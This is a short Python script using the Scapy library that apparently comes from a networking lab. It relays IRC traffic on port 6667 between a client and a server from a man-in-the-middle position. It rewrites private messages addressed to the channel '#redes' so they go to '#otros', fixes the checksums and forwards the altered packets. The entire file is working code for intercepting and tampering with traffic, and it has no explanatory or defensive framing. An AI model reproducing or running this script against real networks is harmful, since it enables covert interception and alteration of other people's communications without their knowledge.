def mod_canal(p):
    if not (p.haslayer(IP) and p.haslayer(TCP)) or p[Ether].src == yo:
        return
    dst = ms if p[IP].dst == srv else (mc if p[IP].dst == cli else None)
    if dst is None:
        return
    if p.haslayer(Raw) and b"PRIVMSG #redes" in p[Raw].load:
        print("ORIG:", p[Raw].load, end="  ")
        p[Raw].load = p[Raw].load.replace(b"#redes", b"#otros", 1)
        print("-> MOD:", p[Raw].load)
        del p[IP].len; del p[IP].chksum; del p[TCP].chksum
    sendp(Ether(dst=dst) / p[IP], verbose=0)

sniff(filter="tcp port 6667", prn=mod_canal, store=0)
